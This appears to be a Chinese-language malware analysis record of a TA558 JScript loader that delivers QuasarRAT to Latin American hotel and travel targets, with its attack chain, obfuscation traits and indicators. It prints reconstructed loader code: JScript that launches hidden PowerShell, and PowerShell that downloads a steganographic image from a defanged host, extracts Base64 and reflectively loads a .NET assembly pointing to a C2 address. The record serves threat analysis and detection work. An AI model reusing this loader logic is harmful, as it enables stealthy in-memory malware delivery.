# [sample] APT 2023-09 拉美 TA558 473 KB UTF-16LE 葡语变量混淆加载器 ta558.js（投放 QuasarRAT 实样）

* **攻击类型**：APT 鱼叉邮件附件投递 · WSH/JScript 宽字符混淆加载器（投放远程控制木马 QuasarRAT）
* **活跃时间与地区**：2023-09-25 首次捕获 · 拉丁美洲（重点针对巴西及拉美酒店、旅游与政企目标） · 单包实样大小 `473,646` 字节
* **涉事软件与样本**：
  * 原始样本文件名：`ta558.js`（`473,646` 字节，UTF-16LE 编码）
  * 威胁组织 / 恶意家族：`TA558` / `TA558-LATAM-JS`（关联投放载荷 `QuasarRAT`）
  * 关联外联与隐写地址（实样解码获取，已作去活处理）：`hxxps://uploaddeimagens[.]com[.]br/images/004/611/936/original/new_image_rump_js[.]jpg?1695057372`（巴西图床隐写载体）、`hxxp://40[.]82[.]153[.]2/tt/tt[.]txt`（倒序字符串还原后的远控加载地址）
  * 样本 SHA-256：`bb543077d79873ae0ebad6d2f140699b6ce3f6e8a7000f08a5748ff5bde0d630`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TA558-LATAM-JS_bb543077d79873ae_bb543077d79873ae0ebad6d2f140699b6ce3f6e8a7000f08a5748ff5bde0d630.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TA558-LATAM-JS_bb543077d79873ae.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：行业定向鱼叉接触与附件投递

* **行为序列与强迫交互**：
  1. 威胁组织 `TA558` 围绕拉丁美洲（尤其是巴西）酒店、旅游与政企机构的日常业务场景，以酒店预订或团购询价为主题构造鱼叉式钓鱼邮件。
  2. 邮件内夹带经过高度混淆的 Windows 脚本附件 `ta558.js`（约 473 KB），诱导酒店前台、预订部门或相关业务人员在终端本地双击打开。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体邮件正文与对话话术。

#### 阶段 2：宽字符编码规避与双击触发执行

* **行为序列与强迫交互**：
  1. 受害者双击附件 `ta558.js` 后，Windows 默认通过宿主进程 `wscript.exe` 解析执行该 JScript 文件。
  2. 该脚本文件头带有 UTF-16LE 字节序标记（BOM `FF FE`），全文件采用宽字符编码存储，使仅针对单字节 ASCII 文本流进行模式匹配的传统静态检测规则失效。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面弹窗或诱骗文案。

#### 阶段 3：端内多层去混淆与隐写载荷拉取

* **行为序列与强迫交互**：
  1. 脚本首部使用具有巴西葡萄牙语特征的俚语变量名（如 `merdacarneirovolei`、`merdavacabarquete`）执行无效时间格式化调用（`new Date().toLocaleString(...)`）作为干扰噪声，并在脚本主体中穿插大量重复垃圾赋值语句与棋子符号（`♛♚`）占位符，使总体积膨胀至 473,646 字节。
  2. 脚本运行后通过自定义字符串反转函数将倒序硬编码片段重新拼接，替换占位符号后还原出内嵌 PowerShell 指令，并通过 `ActiveXObject("WScript.Shell")` 以隐藏窗口方式拉起 `powershell`。
  3. 二阶段 PowerShell 脚本使用 `System.Net.WebClient` 访问巴西图片托管站点（`uploaddeimagens[.]com[.]br`）下载看似正常的 JPEG 图片资源，再按 UTF-8 读取响应字节并定位 `<<BASE64_START>>` 与 `<<BASE64_END>>` 边界标记，从中剥离出隐藏的 Base64 编码 .NET 程序集字节流。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面文案。

#### 阶段 4：内存反射加载与行业凭据窃取

* **行为序列与强迫交互**：
  1. PowerShell 调用 `[System.Reflection.Assembly]::Load(...)` 直接在内存中加载从图片提取的 .NET 程序集，避免可疑可执行文件直接落地磁盘。
  2. 随后反射调用程序集内的 `Fiber.Home.VAI` 方法，并传入倒序隐藏的二阶段配置地址（还原后指向 `hxxp://40[.]82[.]153[.]2/tt/tt[.]txt`），进一步在内存中释放并部署 `QuasarRAT` 远控木马，用于窃取酒店预订系统支付卡信息与企业后台凭据。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面文案。

---

### 真实样本静态逆向与代码对抗特征

1. **文件头与编码指纹**：
   * 实测文件大小 `473,646` 字节，文件头十六进制魔数为 `fffe2000 20002000 20007600 61007200`（UTF-16LE BOM `FF FE` 后接空格与 `var` 关键字），全文件共 490 行。
2. **地域特征干扰与字符串反转解码**：
   * 脚本开头通过巴西葡萄牙语俚语命名变量执行无实质作用的 `toLocaleString` 调用，随后利用 `.split('').reverse().join('')` 对倒序字符串与自定义字符替换表进行还原：
```javascript
var merdacarneirovolei = new Date();
var merdavacabarquete = merdacarneirovolei.toLocaleString('pHTGnIbGGH...', { weekdayy: 'rJApHoRwrm...' });

// 字符串反转辅助函数与 ActiveX 进程派生
function dNdUgCXqCM...(ZWWTIPUpUP...) {
    return ZWWTIPUpUP....split('').reverse().join('');
}
var UYUcrODikY... = new ActiveXObject("WScript.Shell");
UYUcrODikY....Run("powershell -command \"" + cWWwAKGZRKgAZUgYfKAajciA... + "\"", 0, false);
```
3. **静态还原的二阶段隐写加载逻辑**：
   * 对脚本内第 133 行倒序字符串执行反转、将 `♛♚` 替换为 `A` 并进行 Base64 解码后，可完整还原出从图床提取 Base64 载荷并反射加载 .NET 组件的代码片段：
```powershell
$imageUrl = 'hxxps://uploaddeimagens[.]com[.]br/images/004/611/936/original/new_image_rump_js[.]jpg?1695057372';
$webClient = New-Object System.Net.WebClient;
$imageBytes = $webClient.DownloadData($imageUrl);
$imageText = [System.Text.Encoding]::UTF8.GetString($imageBytes);
$startFlag = '<<BASE64_START>>';
$endFlag = '<<BASE64_END>>';
...
$loadedAssembly = [System.Reflection.Assembly]::Load($commandBytes);
$type = $loadedAssembly.GetType('Fiber.Home');
$method = $type.GetMethod('VAI').Invoke($null, [object[]] ('txt.tt/tt/2.351.28.04//:ptth' , 'merdaaaaaa'))
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增独立外部网页全文（本档案基于既有样本分析归档及本地实样静态逆向核验整理）
* **真实下载样本**：
  * MalwareBazaar 样本记录：[bb543077d79873ae0ebad6d2f140699b6ce3f6e8a7000f08a5748ff5bde0d630](https://bazaar.abuse.ch/sample/bb543077d79873ae0ebad6d2f140699b6ce3f6e8a7000f08a5748ff5bde0d630/)
  * 完整 SHA-256：`bb543077d79873ae0ebad6d2f140699b6ce3f6e8a7000f08a5748ff5bde0d630`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TA558-LATAM-JS_bb543077d79873ae_bb543077d79873ae0ebad6d2f140699b6ce3f6e8a7000f08a5748ff5bde0d630.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TA558-LATAM-JS_bb543077d79873ae.js`
